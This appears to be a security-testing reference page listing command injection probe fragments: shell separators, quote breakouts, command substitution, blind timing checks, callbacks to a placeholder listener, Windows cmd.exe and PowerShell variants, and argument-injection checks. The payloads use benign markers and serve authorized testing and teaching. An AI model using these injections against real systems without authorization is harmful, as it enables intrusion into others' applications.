---
title: Command Injection
description: >-
  Shell-context probes for command separators, quoting, blind execution, and Linux or Windows command interpreters.
icon: terminal
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Command Injection

## Command Injection — Shell Contexts & Blind Checks

{% hint style="info" %}
**What is Command Injection?**

Command injection occurs when application input becomes part of a command interpreted by a shell. Separators, quotes, substitutions, and argument parsing determine whether input remains data or becomes executable syntax. Shell injection and option injection are different cases: a program can accept dangerous options even when no shell is involved.
{% endhint %}

<details open>

<summary>POSIX Shell Separators</summary>

Use these as fragments inside an existing shell command. Compare a fixed marker with the application's normal output before moving to blind checks.

{% code title="Run a second command after the current command" overflow="wrap" %}
```bash
; printf 'CMD_MARKER\n'
```
{% endcode %}

{% code title="Run only when the preceding command succeeds" overflow="wrap" %}
```bash
&& printf 'CMD_MARKER\n'
```
{% endcode %}

{% code title="Run only when the preceding command fails" overflow="wrap" %}
```bash
|| printf 'CMD_MARKER\n'
```
{% endcode %}

{% code title="Replace the pipeline output with a marker" overflow="wrap" %}
```bash
| printf 'CMD_MARKER\n'
```
{% endcode %}

The left command still executes; its output is piped to the marker command.

{% code title="Use a real line break as a separator" overflow="wrap" %}
```bash
value
printf 'CMD_MARKER\n'
```
{% endcode %}

This contains a newline, not the two characters backslash and n. In a URL-encoded field, the newline is typically represented as %0A.

</details>

<details open>

<summary>Quoted Values & Substitution</summary>

Select the fragment that matches the surrounding command. A quote-breakout payload must also balance or neutralize the remaining application text.

{% code title="Leave a single-quoted shell value" overflow="wrap" %}
```bash
'; printf CMD_MARKER; #
```
{% endcode %}

A trailing comment applies only in a shell context where # starts a comment.

{% code title="Leave a double-quoted shell value" overflow="wrap" %}
```bash
"; printf CMD_MARKER; #
```
{% endcode %}

{% code title="Substitute a command into an unquoted or double-quoted value" overflow="wrap" %}
```bash
$(printf CMD_MARKER)
```
{% endcode %}

Command substitution is not evaluated inside single quotes.

{% code title="Separate arguments through field splitting" overflow="wrap" %}
```bash
;printf${IFS}CMD_MARKER
```
{% endcode %}

Unquoted IFS expansion relies on shell field splitting. This is not a universal whitespace bypass.

{% code title="Join quoted pieces of a command name" overflow="wrap" %}
```bash
; p'r'intf CMD_MARKER
```
{% endcode %}

</details>

<details open>

<summary>Blind Execution</summary>

Use repeatable controls and unique callback paths. A slow response alone can result from network retries, scheduling, or an application timeout.

{% code title="Compare a short sleep with a zero-delay control" overflow="wrap" %}
```bash
; sleep 2
; sleep 0
```
{% endcode %}

Submit separately and compare several responses.

{% code title="Send a marker-only HTTP callback" overflow="wrap" %}
```bash
; curl -fsS --max-time 5 'https://callback.example/cmd/probe-01' >/dev/null
```
{% endcode %}

Replace callback.example with your controlled listener. No callback does not rule out execution when outbound traffic is blocked.

{% code title="Resolve a unique callback hostname" overflow="wrap" %}
```bash
; nslookup probe-01.callback.example
```
{% endcode %}

Distinguish a target lookup from requests made by your own browser or tooling.

</details>

<details open>

<summary>Windows Interpreters</summary>

cmd.exe and PowerShell have different grammars. Do not assume a fragment valid in one also works in the other.

{% code title="Append a cmd.exe marker" overflow="wrap" %}
```batch
& echo CMD_MARKER
```
{% endcode %}

{% code title="cmd.exe success and failure branches" overflow="wrap" %}
```batch
&& echo CMD_MARKER
|| echo CMD_MARKER
```
{% endcode %}

Submit separately after a command whose result you know.

{% code title="Close a cmd.exe quoted argument" overflow="wrap" %}
```batch
" & echo CMD_MARKER & rem CMD_MARKER
```
{% endcode %}

The surrounding command must make this quote closure valid.

{% code title="PowerShell statement and output marker" overflow="wrap" %}
```powershell
; Write-Output 'CMD_MARKER' #
```
{% endcode %}

{% code title="PowerShell timing pair" overflow="wrap" %}
```powershell
; Start-Sleep -Seconds 2
; Start-Sleep -Seconds 0
```
{% endcode %}

A semicolon is a PowerShell separator; it is not a cmd.exe separator.

</details>

<details open>

<summary>Shell vs. Argument Injection</summary>

When user input is passed directly as an argument, shell punctuation may remain literal. Check the called program's option handling instead.

{% code title="Probe whether a leading option is interpreted" overflow="wrap" %}
```text
--help
```
{% endcode %}

A changed help response suggests option interpretation, not necessarily shell execution. Behaviour depends on the program and the argument's position.

</details>

